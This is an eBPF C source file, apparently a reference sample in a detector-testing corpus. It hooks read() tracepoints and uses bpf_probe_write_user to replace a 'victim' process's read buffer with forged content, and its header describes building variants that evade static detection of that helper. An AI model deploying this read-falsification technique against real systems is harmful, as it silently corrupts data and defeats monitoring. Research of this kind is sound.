// falsify.bpf.c — REFERENCE "falsify a file read" program (Pair A original),
// loadable-corpus rewrite (Task 7, docs/superpowers/specs/2026-11-28-loadable-corpus-design.md).
//
// Effect (technique unchanged): when a process whose comm is "victim" read()s a
// file whose contents begin with the known plant marker, the bytes it receives
// are replaced with attacker-chosen content — using the flagged helper
// bpf_probe_write_user (#36). This is the behavior an evasion variant must
// reproduce WITHOUT that helper (see the variants/).
//
// Helper-id map (preserved EXACTLY by the rewrite; the D2/D3 static verdicts
// key on these ids — regression gate: results/static-verdicts-pre-rewrite.tsv):
//   #14 bpf_get_current_pid_tgid  worker correlation key (pid_tgid -> buffer)
//   #16 bpf_get_current_comm      worker guard (comm == "victim")
//   #2  bpf_map_update_elem       stash the read buffer pointer at read entry
//   #1  bpf_map_lookup_elem       recover it at read exit
//   #3  bpf_map_delete_elem       drop it after the deed
//   #112 bpf_probe_read_user      verify the plant marker before writing
//   #36 bpf_probe_write_user      THE flagged write — the deed
// Sections preserved EXACTLY: tracepoint/syscalls/sys_enter_read,
// tracepoint/syscalls/sys_exit_read (plain loadable hooks on the 6.8 guest;
// no substitute needed).
//
// CO-RE rewrite changes (the only ones): includes "vmlinux-local.h" (kernel
// type snapshot per the compile contract), the "inflight" stash becomes a real
// libbpf map (SEC(".maps"), BPF_MAP_TYPE_HASH), and the marker constant moves
// from "REAL" to the harness canary prefix "PLANT" (the plant file now carries
// the harness canary PLANT-FALSIFY-CANARY instead of REAL-SECRET-CONTENTS).
//
// Safety / blast radius (unchanged): the overwrite only fires when
//   (a) the current task's comm == "victim", AND
//   (b) the buffer actually starts with the "PLANT" marker,
// so it touches exactly the harness worker reading the harness plant file
// (/var/tmp/plant.txt, written by /root/deed/triggers/falsify.sh `plant`),
// nothing else.
//
// Deed (manifest isolated-vm/deed/manifests/falsify/falsify.manifest.json):
// `falsify.sh plant` writes the canary, then `falsify.sh worker-victim` runs a
// worker (comm "victim") that raw read(2)s the plant file into its buffer.
// This program captures the buffer pointer at read entry, checks the marker at
// read exit, and overwrites the buffer with the forged sentinel
// FAKE-INJECTED-BY-EBPF (clamped to the bytes read).
//
// IN-GUEST FINDING (first deed run, recorded in the task-7 report): a cat-copy
// worker does NOT read(2) the plant on this guest -- coreutils cat copies
// regular-file to regular-file with a kernel-side copy (copy_file_range), so
// this tracepoint pair never sees the worker's buffer and the canary passes
// through untouched. worker-victim therefore sets its comm via
// prctl(PR_SET_NAME) and raw-read(2)s the plant itself (the deed contract:
// a worker that genuinely read(2)s the harness plant file).
//
// Verified (manifest verify): the worker records the bytes it received to
// /var/tmp/worker-received.txt; `falsify.sh verify-fake` asserts they contain
// the forged sentinel and NOT the canary (prints DEED_OK).

#include "vmlinux-local.h"
#include <bpf/bpf_helpers.h>

char LICENSE[] SEC("license") = "GPL";

// ---- stable tracepoint ABI layouts (syscalls/sys_enter_*, sys_exit_*) --------
struct sys_enter_read_ctx {
    unsigned long long _pad;   // struct trace_entry (8 bytes)
    long               id;     // syscall nr
    unsigned long      args[6]; // args[0]=fd, args[1]=buf, args[2]=count
};
struct sys_exit_read_ctx {
    unsigned long long _pad;
    long               id;
    long               ret;    // bytes read
};

// pid_tgid -> user buffer pointer captured at read() entry (real libbpf map)
struct {
    __uint(type, BPF_MAP_TYPE_HASH);
    __uint(max_entries, 1024);
    __type(key, __u64);
    __type(value, __u64);
} inflight SEC(".maps");

static const char FAKE[] = "FAKE-INJECTED-BY-EBPF";
#define MARKER_LEN 5   // compare first 5 bytes against "PLANT" (harness canary prefix)

static __always_inline int is_victim(void)
{
    char comm[16] = {};
    bpf_get_current_comm(&comm, sizeof(comm));
    // comm == "victim"
    return comm[0]=='v' && comm[1]=='i' && comm[2]=='c' &&
           comm[3]=='t' && comm[4]=='i' && comm[5]=='m' && comm[6]=='\0';
}

SEC("tracepoint/syscalls/sys_enter_read")
int on_enter_read(struct sys_enter_read_ctx *ctx)
{
    if (!is_victim())
        return 0;
    __u64 key = bpf_get_current_pid_tgid();
    __u64 buf = (__u64)ctx->args[1];
    bpf_map_update_elem(&inflight, &key, &buf, BPF_ANY);
    return 0;
}

SEC("tracepoint/syscalls/sys_exit_read")
int on_exit_read(struct sys_exit_read_ctx *ctx)
{
    __u64 key = bpf_get_current_pid_tgid();
    __u64 *bufp = bpf_map_lookup_elem(&inflight, &key);
    if (!bufp)
        return 0;
    void *buf = (void *)*bufp;
    bpf_map_delete_elem(&inflight, &key);

    long ret = ctx->ret;
    if (ret <= 0)
        return 0;

    // Only overwrite a buffer that really holds the known plant content.
    char marker[MARKER_LEN] = {};
    if (bpf_probe_read_user(&marker, sizeof(marker), buf) != 0)
        return 0;
    if (!(marker[0]=='P' && marker[1]=='L' && marker[2]=='A' &&
          marker[3]=='N' && marker[4]=='T'))
        return 0;

    // Clamp the write to the smaller of (bytes read, fake length).
    __u64 n = sizeof(FAKE);            // includes trailing NUL
    if ((__u64)ret < n)
        n = (__u64)ret;
    bpf_probe_write_user(buf, (void *)FAKE, n);
    return 0;
}